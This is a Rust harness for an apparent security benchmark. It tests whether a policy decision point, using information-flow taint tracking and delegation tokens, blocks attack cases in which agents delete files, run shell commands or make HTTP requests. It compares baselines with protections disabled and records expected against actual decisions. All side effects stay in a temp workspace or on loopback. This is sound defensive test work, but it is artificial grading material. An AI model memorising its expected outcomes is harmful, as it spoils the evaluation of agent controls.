use std::collections::{BTreeSet, HashMap};
use std::fs;
use std::io::{self, Cursor, Read};
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Component, Path, PathBuf};
use std::process::{ChildStderr, Command, ExitStatus, Stdio};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use axum::Router;
use axum::body::{Body, to_bytes};
use axum::extract::{Request, State};
use axum::middleware::{self, Next};
use axum::response::Response;
use axum::routing::{any, post};
use dbox_node::{
    DistributedBoxNode, DistributedEgressInterceptor, NodeConfig, PdpClient, PdpClientConfig,
    StdioMcpProxy,
};
use dbox_proto::{
    ACTION_AGENT_HANDOFF, ACTION_AGENT_MESSAGE, ACTION_FS_DELETE, ACTION_FS_MOVE, ACTION_FS_READ,
    ACTION_FS_WRITE, ACTION_HTTP_REQUEST, ACTION_MCP_CALL, ACTION_SHELL_EXEC, ACTION_SHELL_SPAWN,
    ACTION_TAINT_DECLASSIFY, ACTION_TAINT_ENDORSE, AdvanceEpochRequest, ApiError, DecideResponse,
    DecisionKind, DeclassifyRequest, DelegationCaveat, DelegationToken, EndpointSpec,
    EndorseRequest, Event, FS_DELETE_OPERATION_TYPE, FS_MOVE_OPERATION_TYPE,
    FS_READ_OPERATION_TYPE, FS_RESPONSE_RESULT_TYPE, FS_WRITE_OPERATION_TYPE, FileObjectMeta,
    IssueApprovalRequest, IssueDelegationRequest, KIND_ERROR, KIND_REQUEST, KIND_RESPONSE,
    NodeIdentity, RegistryConfig, RequestEnvelope, RuntimeControlsConfig, TaintLabel, Value,
    build_event, entity_value, sha256_hex,
};
use dbox_server::{
    AuthConfig, DelegationConfig, EgressBudgetConfig, PdpConfig, PdpError, PdpService,
    RetentionConfig, RuntimeOptions, ScopedToken, SecurityBenchOptions, SecurityConfig,
    build_router_with_auth, parse_registry_config_toml,
};
use dogwood_local_engine::{DurableLog, Write as LogWrite};
use egress_gateway::{EffectAttempt, EffectInterceptor as _, EffectOutcome, McpFrame, MitmConfig};
use serde::Serialize;
use serde_json::Value as JsonValue;
use tempfile::TempDir;
use tokio::net::TcpListener;
use tokio::sync::{Barrier, Semaphore, oneshot};
use tokio::task::JoinHandle;

use crate::common::{AnyResult, JsonlWriter, NANOS_PER_SEC};

const IFC_FULL_POLICY: &str = include_str!("../../policies/ifc_full.dw");
const IFC_GROUP_FREEZE_POLICY: &str = include_str!("../../policies/ifc_group_freeze.dw");
const IFC_SUITE_CONFIG_TOML: &str = include_str!("../../config/ifc_suite_config.toml");

const DELEG_KEY: &[u8] = b"dbox-ifc-suite-deleg-key-v1-0123456789";
const APPROVAL_KEY: &[u8] = b"dbox-ifc-suite-approval-key-0123456789";

const ALL_CASES: &[&str] = &[
    "D1", "D2", "D3", "D4", "D5", "D6", "D7", "D8", "D9", "D10", "D11", "D12", "D13", "D14", "I1",
    "I2", "I3", "I4", "P1", "P2", "P3", "P4", "P5", "P6", "P7", "P8", "P9", "P10", "P11", "M1",
    "M2", "M3", "M4", "M5", "M6", "M7", "M8", "M9", "U1", "U2", "U3", "U4",
];

const SMOKE_CASES: &[&str] = &[
    "D1", "D4", "D11", "D14", "I1", "I3", "I4", "P1", "P6", "P11", "M5", "M7", "M9", "U1", "U4",
];

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Baseline {
    B0,
    B1,
    B2a,
    B2b,
    B2c,
    B2d,
    B3,
}

impl Baseline {
    const ALL: [Self; 7] = [
        Self::B0,
        Self::B1,
        Self::B2a,
        Self::B2b,
        Self::B2c,
        Self::B2d,
        Self::B3,
    ];

    fn as_str(self) -> &'static str {
        match self {
            Self::B0 => "B0",
            Self::B1 => "B1",
            Self::B2a => "B2a",
            Self::B2b => "B2b",
            Self::B2c => "B2c",
            Self::B2d => "B2d",
            Self::B3 => "B3",
        }
    }

    fn has_security(self) -> bool {
        !matches!(self, Self::B0 | Self::B1)
    }

    fn eff_group(self, agent: &str, group: &str) -> String {
        match self {
            Self::B0 => format!("{group}-{agent}"),
            _ => group.to_owned(),
        }
    }

    fn policy(self, short_window: bool) -> String {
        match self {
            Self::B0 => strip_temporal_rules(IFC_GROUP_FREEZE_POLICY),
            Self::B1 => {
                if short_window {
                    IFC_GROUP_FREEZE_POLICY.replace("within 60s", "within 1s")
                } else {
                    IFC_GROUP_FREEZE_POLICY.to_owned()
                }
            }
            _ => IFC_FULL_POLICY.to_owned(),
        }
    }

    fn bench_options(self) -> SecurityBenchOptions {
        match self {
            Self::B2a => SecurityBenchOptions {
                disable_obligations: true,
                ..SecurityBenchOptions::default()
            },
            Self::B2b => SecurityBenchOptions {
                disable_cedar_nt: true,
                ..SecurityBenchOptions::default()
            },
            Self::B2c => SecurityBenchOptions {
                post_record_propagation: true,
                ..SecurityBenchOptions::default()
            },
            Self::B2d => SecurityBenchOptions {
                disable_boundary_controls: true,
                ..SecurityBenchOptions::default()
            },
            Self::B0 | Self::B1 | Self::B3 => SecurityBenchOptions::default(),
        }
    }

    fn security_config(
        self,
        registry: RegistryConfig,
        runtime_controls: RuntimeControlsConfig,
    ) -> SecurityConfig {
        if !self.has_security() {
            return SecurityConfig::default();
        }
        let mut deleg = DelegationConfig::with_key("k1", DELEG_KEY.to_vec());
        if self != Self::B2a {
            deleg = deleg.with_non_ambient("agent-svc");
        }
        SecurityConfig {
            delegation: Some(deleg),
            registry: Some(registry),
            legacy_sources: Vec::new(),
            runtime_controls: Some(runtime_controls),
            ifc_enabled: true,
            approval_key: Some(APPROVAL_KEY.to_vec()),
        }
    }
}

#[derive(Clone, Debug, Serialize)]
struct EffectRow {
    run_id: String,
    case_id: &'static str,
    family: &'static str,
    baseline: &'static str,
    is_attack: bool,
    step_idx: usize,
    action: &'static str,
    actor: String,
    group: String,
    is_clean_sibling: bool,
    expected_decision: &'static str,
    actual_decision: &'static str,
    expected_rules: Vec<String>,
    matched_rules: Vec<String>,
    http_status: u16,
    error_code: Option<String>,
    side_effect_observed: bool,
    outcome_recorded: bool,
    tainted_principals: Option<usize>,
    total_principals: Option<usize>,
    notes: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    outcome_expected: Option<bool>,
    applicable: bool,
    observation_scope: &'static str,
}

fn is_expected_policy_rejection(status: u16, code: &str) -> bool {
    matches!(
        (status, code),
        (
            403,
            "FORBIDDEN" | "DELEGATION_INVALID" | "DELEGATION_REVOKED" | "DECLASSIFY_FORBIDDEN"
        ) | (
            429,
            "DELEGATION_FANOUT_EXCEEDED" | "TAINT_CAPACITY_EXCEEDED" | "GROUP_CAPACITY_EXCEEDED"
        )
    )
}

fn decision_for_api_error(api_err: &ApiError) -> (u16, String, &'static str) {
    let status = api_err.status_code();
    let code = api_err.error.code.clone();
    let decision = if is_expected_policy_rejection(status, &code) {
        "deny"
    } else {
        "error"
    };
    (status, code, decision)
}

fn is_corrupt_metadata_error(msg: &str) -> bool {
    let lower = msg.to_ascii_lowercase();
    lower.contains("corrupt")
        || lower.contains("missing non-empty")
        || lower.contains("dangling")
        || lower.contains("invalid")
        || lower.contains("failed to deserialize")
}

fn event_input_str<'a>(event: &'a Event, key: &str) -> Option<&'a str> {
    match event.field("input", key) {
        Some(Value::String(s)) => Some(s.as_str()),
        _ => None,
    }
}

fn event_input_entity_id<'a>(event: &'a Event, key: &str) -> Option<&'a str> {
    match event.field("input", key) {
        Some(Value::Entity { id, .. }) => Some(id.as_str()),
        _ => None,
    }
}

fn map_sandbox_target_path(workspace_dir: &Path, event_path: &str) -> PathBuf {
    let stripped = event_path
        .strip_prefix("~/")
        .or_else(|| event_path.strip_prefix('/'))
        .unwrap_or(event_path);
    let mut target = workspace_dir.to_path_buf();
    for component in Path::new(stripped).components() {
        if let Component::Normal(part) = component {
            target.push(part);
        }
    }
    if target == workspace_dir {
        target.push("default_target.txt");
    }
    target
}

fn ensure_parent_dir(path: &Path) -> AnyResult<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
    }
    Ok(())
}

enum ExecTargetGuard {
    FsDelete {
        target_file: PathBuf,
        existed_before: bool,
    },
    FsWrite {
        target_file: PathBuf,
        before_bytes: Option<Vec<u8>>,
        payload: Vec<u8>,
    },
    FsMove {
        src_file: PathBuf,
        target_file: PathBuf,
        before_bytes: Option<Vec<u8>>,
    },
    FsReadContent {
        target_file: PathBuf,
        expected_sentinel: Vec<u8>,
        observed_read_buf: Vec<u8>,
    },
    FsReadMetadata {
        target_file: PathBuf,
        observed_read_buf: Vec<u8>,
    },
    FsEnumerate {
        target_dir: PathBuf,
        observed_read_buf: Vec<u8>,
    },
    ShellExec {
        marker_file: PathBuf,
        before_bytes: Option<Vec<u8>>,
    },
}

impl ExecTargetGuard {
    fn prepare(
        workspace_dir: &Path,
        case_id: &str,
        baseline: &str,
        step_idx: usize,
        action: &str,
        req_event: &Event,
    ) -> AnyResult<Self> {
        match action {
            ACTION_FS_DELETE => {
                let event_path = event_input_str(req_event, "path").unwrap_or("~/proj/target.txt");
                let target_file = map_sandbox_target_path(workspace_dir, event_path);
                ensure_parent_dir(&target_file)?;
                let sentinel = format!("dbox-delete-target-{case_id}-{baseline}-step{step_idx}\n");
                fs::write(&target_file, sentinel)?;
                let existed_before = target_file.exists();
                Ok(Self::FsDelete {
                    target_file,
                    existed_before,
                })
            }
            ACTION_FS_WRITE => {
                let event_path = event_input_str(req_event, "path").unwrap_or("~/proj/write.txt");
                let target_file = map_sandbox_target_path(workspace_dir, event_path);
                ensure_parent_dir(&target_file)?;
                let before_bytes = fs::read(&target_file).ok();
                let mut payload =
                    format!("dbox-write-{case_id}-{baseline}-step{step_idx}\n").into_bytes();
                if before_bytes.as_deref() == Some(payload.as_slice()) {
                    payload.extend_from_slice(b"-updated\n");
                }
                Ok(Self::FsWrite {
                    target_file,
                    before_bytes,
                    payload,
                })
            }
            ACTION_FS_MOVE => {
                let event_path = event_input_str(req_event, "path").unwrap_or("~/proj/moved.txt");
                let target_file = map_sandbox_target_path(workspace_dir, event_path);
                ensure_parent_dir(&target_file)?;
                let before_bytes = fs::read(&target_file).ok();
                let mut payload =
                    format!("dbox-move-{case_id}-{baseline}-step{step_idx}\n").into_bytes();
                if before_bytes.as_deref() == Some(payload.as_slice()) {
                    payload.extend_from_slice(b"-updated\n");
                }
                let src_file = workspace_dir
                    .join(".move_sources")
                    .join(format!("step_{step_idx}.src"));
                ensure_parent_dir(&src_file)?;
                fs::write(&src_file, &payload)?;
                Ok(Self::FsMove {
                    src_file,
                    target_file,
                    before_bytes,
                })
            }
            ACTION_FS_READ => {
                let event_path = event_input_str(req_event, "path").unwrap_or("~/proj/read.txt");
                let op = event_input_entity_id(req_event, "operation").unwrap_or("read_content");
                let target_path = map_sandbox_target_path(workspace_dir, event_path);
                match op {
                    "enumerate" => {
                        fs::create_dir_all(&target_path)?;
                        let seed_file = target_path.join(".env");
                        if !seed_file.exists() {
                            fs::write(
                                &seed_file,
                                format!("dbox-sentinel-{case_id}-{baseline}-step{step_idx}\n"),
                            )?;
                        }
                        Ok(Self::FsEnumerate {
                            target_dir: target_path,
                            observed_read_buf: Vec::new(),
                        })
                    }
                    "read_metadata" => {
                        ensure_parent_dir(&target_path)?;
                        if !target_path.exists() {
                            fs::write(
                                &target_path,
                                format!("dbox-sentinel-{case_id}-{baseline}-step{step_idx}\n"),
                            )?;
                        }
                        Ok(Self::FsReadMetadata {
                            target_file: target_path,
                            observed_read_buf: Vec::new(),
                        })
                    }
                    _ => {
                        ensure_parent_dir(&target_path)?;
                        let expected_sentinel = match fs::read(&target_path) {
                            Ok(bytes) if !bytes.is_empty() => bytes,
                            _ => {
                                let bytes =
                                    format!("dbox-sentinel-{case_id}-{baseline}-step{step_idx}\n")
                                        .into_bytes();
                                fs::write(&target_path, &bytes)?;
                                bytes
                            }
                        };
                        Ok(Self::FsReadContent {
                            target_file: target_path,
                            expected_sentinel,
                            observed_read_buf: Vec::new(),
                        })
                    }
                }
            }
            ACTION_SHELL_EXEC => {
                let marker_dir = workspace_dir.join(".shell_markers");
                fs::create_dir_all(&marker_dir)?;
                let marker_file = marker_dir.join(format!("step_{step_idx}.marker"));
                let _ = fs::remove_file(&marker_file);
                let before_bytes = fs::read(&marker_file).ok();
                Ok(Self::ShellExec {
                    marker_file,
                    before_bytes,
                })
            }
            other => Err(format!("unsupported pdp_guarded_executor action: {other}").into()),
        }
    }

    fn execute(&mut self) -> AnyResult<()> {
        match self {
            Self::FsDelete { target_file, .. } => {
                fs::remove_file(target_file)?;
            }
            Self::FsWrite {
                target_file,
                payload,
                ..
            } => {
                fs::write(target_file, payload)?;
            }
            Self::FsMove {
                src_file,
                target_file,
                ..
            } => {
                fs::rename(src_file, target_file)?;
            }
            Self::FsReadContent {
                target_file,
                observed_read_buf,
                ..
            } => {
                *observed_read_buf = fs::read(target_file)?;
            }
            Self::FsReadMetadata {
                target_file,
                observed_read_buf,
            } => {
                let meta = fs::metadata(target_file)?;
                *observed_read_buf = format!("len={}", meta.len()).into_bytes();
            }
            Self::FsEnumerate {
                target_dir,
                observed_read_buf,
            } => {
                let mut names = Vec::new();
                for entry in fs::read_dir(target_dir)? {
                    names.push(entry?.file_name().to_string_lossy().into_owned());
                }
                names.sort();
                *observed_read_buf = names.join("\n").into_bytes();
            }
            Self::ShellExec { marker_file, .. } => {
                let status = Command::new("sh")
                    .arg("-c")
                    .arg(r#"printf ok > "$DBOX_PROBE_MARKER""#)
                    .env("DBOX_PROBE_MARKER", marker_file)
                    .stdin(Stdio::null())
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .status()?;
                if !status.success() {
                    return Err(format!("shell probe exited with status {status}").into());
                }
            }
        }
        Ok(())
    }

    fn observe_side_effect(&self) -> bool {
        match self {
            Self::FsDelete {
                target_file,
                existed_before,
            } => *existed_before && !target_file.exists(),
            Self::FsWrite {
                target_file,
                before_bytes,
                ..
            }
            | Self::FsMove {
                target_file,
                before_bytes,
                ..
            } => fs::read(target_file).ok().as_deref() != before_bytes.as_deref(),
            Self::FsReadContent {
                expected_sentinel,
                observed_read_buf,
                ..
            } => !observed_read_buf.is_empty() && observed_read_buf == expected_sentinel,
            Self::FsReadMetadata {
                observed_read_buf, ..
            }
            | Self::FsEnumerate {
                observed_read_buf, ..
            } => !observed_read_buf.is_empty(),
            Self::ShellExec {
                marker_file,
                before_bytes,
            } => fs::read(marker_file).ok().as_deref() != before_bytes.as_deref(),
        }
    }
}

#[derive(Clone)]
struct ProbeUpstreamHandle {
    port: u16,
    state: Arc<UpstreamState>,
    client: reqwest::Client,
}

impl ProbeUpstreamHandle {
    fn hits_for_path(&self, path: &str) -> usize {
        self.state.hits_for_path(path)
    }

    async fn send_request(&self, path: &str) -> AnyResult<()> {
        let url = format!("http://127.0.0.1:{}{path}", self.port);
        let resp = self
            .client
            .post(&url)
            .body("dbox-probe-payload")
            .send()
            .await?;
        let status = resp.status();
        let _ = resp.bytes().await;
        if !status.is_success() {
            return Err(format!("probe upstream returned HTTP {status} for {path}").into());
        }
        Ok(())
    }
}

#[derive(Clone)]
struct CaseCtx {
    run_id: String,
    case_id: &'static str,
    family: &'static str,
    baseline: Baseline,
    base_ifc: RegistryConfig,
    probe_upstream: ProbeUpstreamHandle,
    workspace: Arc<TempDir>,
}

impl CaseCtx {
    fn workspace_dir(&self) -> &Path {
        self.workspace.path()
    }

    fn http_probe_path(&self, tag: &str) -> String {
        format!("/probe/{}/{}/{tag}", self.case_id, self.baseline.as_str())
    }

    fn open_pdp_with_controls(
        &self,
        db_path: Option<PathBuf>,
        registry: RegistryConfig,
        runtime_controls: RuntimeControlsConfig,
        retention: RetentionConfig,
        short_window: bool,
        egress_budget: Option<EgressBudgetConfig>,
    ) -> Result<PdpService, PdpError> {
        let cfg = PdpConfig {
            db_path,
            initial_policy: Some(self.baseline.policy(short_window)),
            override_policy: false,
            retention,
            egress_budget,
        };
        let opts = RuntimeOptions {
            bench_options: self.baseline.bench_options(),
            ..RuntimeOptions::default()
        };
        PdpService::open_with_security(
            cfg,
            opts,
            self.baseline.security_config(registry, runtime_controls),
        )
    }

    fn open_pdp(
        &self,
        db_path: Option<PathBuf>,
        registry: RegistryConfig,
        retention: RetentionConfig,
        short_window: bool,
        egress_budget: Option<EgressBudgetConfig>,
    ) -> Result<PdpService, PdpError> {
        self.open_pdp_with_controls(
            db_path,
            registry,
            RuntimeControlsConfig::default(),
            retention,
            short_window,
            egress_budget,
        )
    }

    fn open_mem_pdp(&self) -> AnyResult<PdpService> {
        Ok(self.open_pdp(
            None,
            self.base_ifc.clone(),
            RetentionConfig::default(),
            false,
            None,
        )?)
    }

    fn tainted_count(&self, svc: &PdpService) -> Option<usize> {
        if !self.baseline.has_security() {
            return None;
        }
        let st = svc.taint_state(None, None).ok()?;
        let distinct: BTreeSet<&str> = st
            .principals
            .iter()
            .filter(|p| !p.label.is_empty())
            .map(|p| p.agent_id.as_str())
            .collect();
        Some(distinct.len())
    }

    #[allow(clippy::too_many_arguments)]
    fn make_row(
        &self,
        step_idx: usize,
        is_attack: bool,
        action: &'static str,
        actor: &str,
        group: &str,
        is_clean_sibling: bool,
        expected_decision: &'static str,
        actual_decision: &'static str,
        expected_rules: &[&str],
        matched_rules: Vec<String>,
        http_status: u16,
        err_code: Option<String>,
        side_effect_observed: bool,
        outcome_recorded: bool,
        tainted_principals: Option<usize>,
        total_principals: usize,
        notes: impl Into<String>,
        outcome_expected: Option<bool>,
        applicable: bool,
        observation_scope: &'static str,
    ) -> EffectRow {
        EffectRow {
            run_id: self.run_id.clone(),
            case_id: self.case_id,
            family: self.family,
            baseline: self.baseline.as_str(),
            is_attack,
            step_idx,
            action,
            actor: actor.to_owned(),
            group: group.to_owned(),
            is_clean_sibling,
            expected_decision,
            actual_decision,
            expected_rules: expected_rules.iter().map(|s| (*s).to_owned()).collect(),
            matched_rules,
            http_status,
            error_code: err_code,
            side_effect_observed,
            outcome_recorded,
            tainted_principals,
            total_principals: Some(total_principals),
            notes: notes.into(),
            outcome_expected,
            applicable,
            observation_scope,
        }
    }

    /// Evaluates a request against `svc` without assuming any external side effect occurred.
    fn eval_pdp_step(
        &self,
        svc: &PdpService,
        actor: &str,
        logical_group: &str,
        req_event: Event,
        envelope: Option<&RequestEnvelope>,
    ) -> (bool, &'static str, Vec<String>, u16, Option<String>) {
        let eff_env = self.baseline.has_security().then_some(envelope).flatten();
        let eff_group = self.baseline.eff_group(actor, logical_group);
        let bound = NodeIdentity::new(actor, &eff_group);
        match svc.decide_with_envelope(req_event, eff_env, Some(&bound)) {
            Ok(resp) => {
                let allowed = resp.decision == DecisionKind::Allow;
                let matched = resp
                    .determining_policies
                    .into_iter()
                    .map(|r| r.id)
                    .collect();
                (
                    allowed,
                    if allowed { "allow" } else { "deny" },
                    matched,
                    200,
                    None,
                )
            }
            Err(api_err) => {
                let (status, code, decision) = decision_for_api_error(&api_err);
                (false, decision, Vec::new(), status, Some(code))
            }
        }
    }

    fn record_if_allowed(
        &self,
        svc: &PdpService,
        actor: &str,
        logical_group: &str,
        allowed: bool,
        resp_event: Option<Event>,
        envelope: Option<&RequestEnvelope>,
    ) -> bool {
        if !allowed {
            return false;
        }
        let Some(out_ev) = resp_event else {
            return false;
        };
        let eff_env = self.baseline.has_security().then_some(envelope).flatten();
        let eff_group = self.baseline.eff_group(actor, logical_group);
        let bound = NodeIdentity::new(actor, &eff_group);
        svc.record_with_envelope(out_ev, eff_env, Some(&bound))
            .is_ok_and(|r| r.recorded)
    }

    /// Pure PDP control-plane decision step with no external host/HTTP/subprocess execution
    /// (`observation_scope = "control_plane"`, `side_effect_observed = false`).
    #[allow(clippy::too_many_arguments)]
    fn decide_protocol_step(
        &self,
        svc: &PdpService,
        step_idx: usize,
        is_attack: bool,
        action: &'static str,
        actor: &str,
        logical_group: &str,
        is_clean_sibling: bool,
        req_event: Event,
        resp_event: Option<Event>,
        envelope: Option<&RequestEnvelope>,
        expected_decision: &'static str,
        expected_rules: &[&str],
        total_principals: usize,
        notes: impl Into<String>,
    ) -> EffectRow {
        let (allowed, actual_decision, matched, status, err_code) =
            self.eval_pdp_step(svc, actor, logical_group, req_event, envelope);
        let outcome_recorded =
            self.record_if_allowed(svc, actor, logical_group, allowed, resp_event, envelope);
        let tainted = self.tainted_count(svc);
        self.make_row(
            step_idx,
            is_attack,
            action,
            actor,
            logical_group,
            is_clean_sibling,
            expected_decision,
            actual_decision,
            expected_rules,
            matched,
            status,
            err_code,
            false,
            outcome_recorded,
            tainted,
            total_principals,
            notes,
            None,
            true,
            "control_plane",
        )
    }

    /// Establishes real target state in `case_workspace_dir` before calling PDP, executes the
    /// mapped file/shell operation only on `Allow`, and unconditionally observes external state
    /// changes afterward.
    #[allow(clippy::too_many_arguments)]
    fn decide_exec_step(
        &self,
        svc: &PdpService,
        step_idx: usize,
        is_attack: bool,
        action: &'static str,
        actor: &str,
        logical_group: &str,
        is_clean_sibling: bool,
        req_event: Event,
        resp_event: Option<Event>,
        envelope: Option<&RequestEnvelope>,
        expected_decision: &'static str,
        expected_rules: &[&str],
        total_principals: usize,
        notes: impl Into<String>,
    ) -> AnyResult<EffectRow> {
        let mut guard = ExecTargetGuard::prepare(
            self.workspace_dir(),
            self.case_id,
            self.baseline.as_str(),
            step_idx,
            action,
            &req_event,
        )?;
        let (allowed, actual_decision, matched, status, err_code) =
            self.eval_pdp_step(svc, actor, logical_group, req_event, envelope);
        if allowed {
            guard.execute()?;
        }
        let side_effect_observed = guard.observe_side_effect();
        let outcome_recorded =
            self.record_if_allowed(svc, actor, logical_group, allowed, resp_event, envelope);
        let tainted = self.tainted_count(svc);
        Ok(self.make_row(
            step_idx,
            is_attack,
            action,
            actor,
            logical_group,
            is_clean_sibling,
            expected_decision,
            actual_decision,
            expected_rules,
            matched,
            status,
            err_code,
            side_effect_observed,
            outcome_recorded,
            tainted,
            total_principals,
            notes,
            None,
            true,
            "pdp_guarded_executor",
        ))
    }

    /// Snapshots upstream hit count before calling PDP, sends a real loopback POST only on
    /// `Allow`, and unconditionally observes upstream hit delta afterward.
    #[allow(clippy::too_many_arguments)]
    async fn decide_http_probe_step(
        &self,
        svc: &PdpService,
        step_idx: usize,
        is_attack: bool,
        action: &'static str,
        actor: &str,
        logical_group: &str,
        is_clean_sibling: bool,
        req_event: Event,
        resp_event: Option<Event>,
        envelope: Option<&RequestEnvelope>,
        expected_decision: &'static str,
        expected_rules: &[&str],
        total_principals: usize,
        notes: impl Into<String>,
    ) -> AnyResult<EffectRow> {
        let probe_path = self.http_probe_path(&format!("step{step_idx}"));
        let before_hits = self.probe_upstream.hits_for_path(&probe_path);
        let (allowed, actual_decision, matched, status, err_code) =
            self.eval_pdp_step(svc, actor, logical_group, req_event, envelope);
        if allowed {
            self.probe_upstream.send_request(&probe_path).await?;
        }
        let side_effect_observed = self.probe_upstream.hits_for_path(&probe_path) > before_hits;
        let outcome_recorded =
            self.record_if_allowed(svc, actor, logical_group, allowed, resp_event, envelope);
        let tainted = self.tainted_count(svc);
        Ok(self.make_row(
            step_idx,
            is_attack,
            action,
            actor,
            logical_group,
            is_clean_sibling,
            expected_decision,
            actual_decision,
            expected_rules,
            matched,
            status,
            err_code,
            side_effect_observed,
            outcome_recorded,
            tainted,
            total_principals,
            notes,
            None,
            true,
            "pdp_guarded_executor",
        ))
    }
}

// ---------------------------------------------------------------------------
// PDP HTTP Server Observer Middleware & Local Upstream HTTP Server
// ---------------------------------------------------------------------------

#[derive(Clone, Debug)]
struct ObservedDecide {
    status: u16,
    decision: Option<DecisionKind>,
    matched_rules: Vec<String>,
    error_code: Option<String>,
}

#[derive(Default)]
struct PdpObserver {
    decides: Mutex<Vec<ObservedDecide>>,
    recorded_ok: AtomicUsize,
}

impl PdpObserver {
    fn cursor(&self) -> (usize, usize) {
        let d = self.decides.lock().unwrap_or_else(|e| e.into_inner()).len();
        let r = self.recorded_ok.load(Ordering::SeqCst);
        (d, r)
    }

    fn since(&self, cursor: (usize, usize)) -> (Vec<ObservedDecide>, usize) {
        let guard = self.decides.lock().unwrap_or_else(|e| e.into_inner());
        let decs = guard[cursor.0.min(guard.len())..].to_vec();
        let recs = self
            .recorded_ok
            .load(Ordering::SeqCst)
            .saturating_sub(cursor.1);
        (decs, recs)
    }
}

async fn observer_middleware(
    State(obs): State<Arc<PdpObserver>>,
    req: Request,
    next: Next,
) -> Response {
    let path = req.uri().path().to_owned();
    let resp = next.run(req).await;
    if path != "/v1/decide" && path != "/v1/record" {
        return resp;
    }
    let status = resp.status().as_u16();
    let (parts, body) = resp.into_parts();
    let bytes = to_bytes(body, 2 * 1024 * 1024).await.unwrap_or_default();
    if path == "/v1/decide" {
        let observed = if status == 200 {
            if let Ok(dr) = serde_json::from_slice::<DecideResponse>(&bytes) {
                ObservedDecide {
                    status,
                    decision: Some(dr.decision),
                    matched_rules: dr.determining_policies.into_iter().map(|r| r.id).collect(),
                    error_code: None,
                }
            } else {
                ObservedDecide {
                    status,
                    decision: None,
                    matched_rules: Vec::new(),
                    error_code: None,
                }
            }
        } else {
            let err_code = serde_json::from_slice::<JsonValue>(&bytes)
                .ok()
                .and_then(|v| v["error"]["code"].as_str().map(str::to_owned));
            let is_deny = err_code
                .as_deref()
                .is_some_and(|code| is_expected_policy_rejection(status, code));
            ObservedDecide {
                status,
                decision: is_deny.then_some(DecisionKind::Deny),
                matched_rules: Vec::new(),
                error_code: err_code,
            }
        };
        obs.decides
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .push(observed);
    } else if path == "/v1/record" && status == 200 {
        let rec_ok = serde_json::from_slice::<JsonValue>(&bytes)
            .ok()
            .and_then(|v| v["recorded"].as_bool())
            .unwrap_or(false);
        if rec_ok {
            obs.recorded_ok.fetch_add(1, Ordering::SeqCst);
        }
    }
    Response::from_parts(parts, Body::from(bytes))
}

struct ObservedServer {
    url: String,
    service: Arc<PdpService>,
    observer: Arc<PdpObserver>,
    shutdown: Option<oneshot::Sender<()>>,
    task: Option<JoinHandle<()>>,
}

impl ObservedServer {
    async fn start(service: PdpService, auth: AuthConfig) -> AnyResult<Self> {
        let service = Arc::new(service);
        let observer = Arc::new(PdpObserver::default());
        let router = build_router_with_auth(Arc::clone(&service), auth).layer(
            middleware::from_fn_with_state(Arc::clone(&observer), observer_middleware),
        );
        let listener = TcpListener::bind("127.0.0.1:0").await?;
        let addr = listener.local_addr()?;
        let (tx, rx) = oneshot::channel::<()>();
        let task = tokio::spawn(async move {
            let _ = axum::serve(listener, router)
                .with_graceful_shutdown(async move {
                    let _ = rx.await;
                })
                .await;
        });
        Ok(Self {
            url: format!("http://{addr}"),
            service,
            observer,
            shutdown: Some(tx),
            task: Some(task),
        })
    }

    async fn stop(mut self) {
        if let Some(tx) = self.shutdown.take() {
            let _ = tx.send(());
        }
        if let Some(task) = self.task.take() {
            let _ = task.await;
        }
    }
}

impl Drop for ObservedServer {
    fn drop(&mut self) {
        if let Some(tx) = self.shutdown.take() {
            let _ = tx.send(());
        }
        if let Some(task) = self.task.take() {
            task.abort();
        }
    }
}

#[derive(Default)]
struct UpstreamState {
    hits: AtomicUsize,
    by_path: Mutex<HashMap<String, usize>>,
}

impl UpstreamState {
    fn hits_for_path(&self, path: &str) -> usize {
        *self
            .by_path
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .get(path)
            .unwrap_or(&0)
    }
}

async fn upstream_ok(State(state): State<Arc<UpstreamState>>, req: Request) -> &'static str {
    let path = req.uri().path().to_owned();
    let _ = to_bytes(req.into_body(), 1024 * 1024).await;
    state.hits.fetch_add(1, Ordering::SeqCst);
    *state
        .by_path
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .entry(path)
        .or_insert(0) += 1;
    "ok"
}

struct UpstreamHttp {
    addr: SocketAddr,
    state: Arc<UpstreamState>,
    shutdown: Option<oneshot::Sender<()>>,
    task: Option<JoinHandle<()>>,
}

impl UpstreamHttp {
    async fn start() -> AnyResult<Self> {
        let state = Arc::new(UpstreamState::default());
        let router = Router::new()
            .route("/upload", post(upstream_ok))
            .route("/{*rest}", any(upstream_ok))
            .with_state(Arc::clone(&state));
        let listener = TcpListener::bind("127.0.0.1:0").await?;
        let addr = listener.local_addr()?;
        let (tx, rx) = oneshot::channel::<()>();
        let task = tokio::spawn(async move {
            let _ = axum::serve(listener, router)
                .with_graceful_shutdown(async move {
                    let _ = rx.await;
                })
                .await;
        });
        Ok(Self {
            addr,
            state,
            shutdown: Some(tx),
            task: Some(task),
        })
    }

    fn hit_count(&self) -> usize {
        self.state.hits.load(Ordering::SeqCst)
    }

    fn probe_handle(&self) -> AnyResult<ProbeUpstreamHandle> {
        let client = reqwest::Client::builder()
            .no_proxy()
            .timeout(Duration::from_secs(5))
            .build()?;
        Ok(ProbeUpstreamHandle {
            port: self.addr.port(),
            state: Arc::clone(&self.state),
            client,
        })
    }

    async fn stop(mut self) {
        if let Some(tx) = self.shutdown.take() {
            let _ = tx.send(());
        }
        if let Some(task) = self.task.take() {
            let _ = task.await;
        }
    }
}

impl Drop for UpstreamHttp {
    fn drop(&mut self) {
        if let Some(tx) = self.shutdown.take() {
            let _ = tx.send(());
        }
        if let Some(task) = self.task.take() {
            task.abort();
        }
    }
}

// ---------------------------------------------------------------------------
// Generic Event, Node, Crypto, and Disk Helpers
// ---------------------------------------------------------------------------

fn strip_temporal_rules(source: &str) -> String {
    let mut out = String::new();
    for block in source.split("\n\n") {
        if !block.contains("when temporal") {
            out.push_str(block);
            out.push_str("\n\n");
        }
    }
    out
}

fn make_temp_home() -> AnyResult<(TempDir, PathBuf)> {
    let dir = tempfile::tempdir()?;
    let canonical = fs::canonicalize(dir.path())?;
    Ok((dir, canonical))
}

